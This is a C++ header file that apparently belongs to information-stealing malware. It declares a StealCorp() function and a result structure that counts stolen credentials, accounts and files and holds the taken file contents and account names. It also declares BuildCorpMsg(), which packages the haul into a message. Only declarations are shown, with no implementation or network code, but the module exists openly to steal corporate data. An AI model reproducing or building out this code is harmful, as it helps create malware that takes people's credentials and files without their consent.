#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct CorpFile {
    std::string rel;
    std::vector<uint8_t> data;
};

struct CorpOut {
    bool found = false;
    long nfiles = 0;
    long ncreds = 0;
    long naccounts = 0;
    std::vector<std::string> accounts;
    std::vector<CorpFile> files;
    std::string summary;
};

CorpOut StealCorp();
std::string BuildCorpMsg(const CorpOut& c);
